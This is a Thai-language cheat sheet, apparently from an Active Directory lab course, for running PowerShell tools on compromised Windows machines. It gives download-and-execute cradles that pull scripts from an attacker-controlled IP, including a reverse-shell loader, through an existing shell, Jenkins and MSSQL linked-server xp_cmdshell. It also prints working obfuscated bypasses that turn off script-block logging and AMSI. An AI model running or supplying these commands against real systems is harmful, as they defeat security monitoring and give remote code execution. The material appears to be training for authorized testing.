### 📋 สถานการณ์ที่ใช้จริงในแล็บ

#### สถานการณ์ที่ 1: มี PowerShell session ปกติในมือ

ใช้เมื่อ: ได้ shell บนเครื่องเหยื่อแล้ว และอยากรัน PowerView หรือ tool อื่นๆ

**รันทีเดียวเลย**
```powershell
powershell -c "iex (iwr http://172.16.100.68/sbloggingbypass.txt -UseBasicParsing);iex (iwr http://172.16.100.68/Amsi-Byp.txt -UseBasicParsing);iex (iwr http://172.16.100.68/PowerView.ps1 -UseBasicParsing)"
```

**รันทีละตัว**
```powershell
# ขั้นที่ 1: ปิดกล้องก่อน
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/sbloggingbypass.txt')

# ขั้นที่ 2: ทำให้ยามตาบอด
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/Amsi-Byp.txt')

# ขั้นที่ 3: รัน tool ที่ต้องการได้เลย
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/PowerView.ps1')
```

#### สถานการณ์ที่ 2: ยิงจาก Jenkins (CI/CD abuse)

ใช้เมื่อ: ได้ reverse shell ผ่าน Jenkins ซึ่งเป็น environment ที่ควบคุมได้ยาก

```powershell
# รวมทุกอย่างในบรรทัดเดียว ใส่ใน download-execute cradle
iex (iwr -UseBasicParsing http://172.16.100.X/sbloggingbypass.txt)
iex (iwr -UseBasicParsing http://172.16.100.X/Amsi-Byp.txt)
iex (iwr -UseBasicParsing http://172.16.100.X/Invoke-PowerShellTcpEx.ps1)
```

#### สถานการณ์ที่ 3: ยิงผ่าน MSSQL Link (SQL Server abuse)

ใช้เมื่อ: exploit SQL Server linked servers แล้วอยากได้ reverse shell กลับมา

```powershell
Get-SQLServerLinkCrawl -Instance dcorp-mssql -Query 'exec master..xp_cmdshell 
''powershell -c "iex (iwr -UseBasicParsing http://172.16.100.x/sbloggingbypass.txt);
iex (iwr -UseBasicParsing http://172.16.100.x/Amsi-Byp.txt);
iex (iwr -UseBasicParsing http://172.16.100.x/Invoke-PowerShellTcpEx.ps1)"''' 
-QueryTarget eu-sqlx
```

---

```powershell
# ลำดับแนะนำ: ปิดกล้อง → ปิดยาม → ปิด history
Remove-Module PSReadline
# [วาง SBLogging bypass]
# [วาง AMSI bypass]
# โหลด tool
```

```powershell
[Reflection.Assembly]::"l`o`AdwIThPa`Rti`AlnamE"(('S'+'ystem'+'.C'+'o'+'re'))."g`E`TTYPE"(('Sys'+'tem.Di'+'agno'+'stics.Event'+'i'+'ng.EventProv'+'i'+'der'))."gET`FI`eLd"(('m'+'_'+'enabled'),('NonP'+'ubl'+'ic'+',Instance'))."seTVa`l`Ue"([Ref]."a`sSem`BlY"."gE`T`TyPE"(('Sys'+'tem'+'.Mana'+'ge'+'ment.Aut'+'o'+'mation.Tracing.'+'PSEtwLo'+'g'+'Pro'+'vi'+'der'))."gEtFIe`Ld"(('e'+'tw'+'Provid'+'er'),('N'+'o'+'nPu'+'b'+'lic,Static')).GetValue($null),0)
```

```powershell
S`eT-It`em ( 'V'+'aR' + 'IA' + (("{1}{0}"-f'1','blE:')+'q2') + ('uZ'+'x') ) ( [TYpE]( "{1}{0}"-F'F','rE' ) ) ; ( Get-varI`A`BLE ( ('1Q'+'2U') +'zX' ) -VaL )."A`ss`Embly"."GET`TY`Pe"(( "{6}{3}{1}{4}{2}{0}{5}" -f('Uti'+'l'),'A',('Am'+'si'),(("{0}{1}" -f '.M','an')+'age'+'men'+'t.'),('u'+'to'+("{0}{2}{1}" -f 'ma','.','tion')),'s',(("{1}{0}"-f 't','Sys')+'em') ) )."g`etf`iElD"( ( "{0}{2}{1}" -f('a'+'msi'),'d',('I'+("{0}{1}" -f 'ni','tF')+("{1}{0}"-f 'ile','a')) ),( "{2}{4}{0}{1}{3}" -f ('S'+'tat'),'i',('Non'+("{1}{0}" -f'ubl','P')+'i'),'c','c,' ))."sE`T`VaLUE"( ${n`ULl},${t`RuE} )
```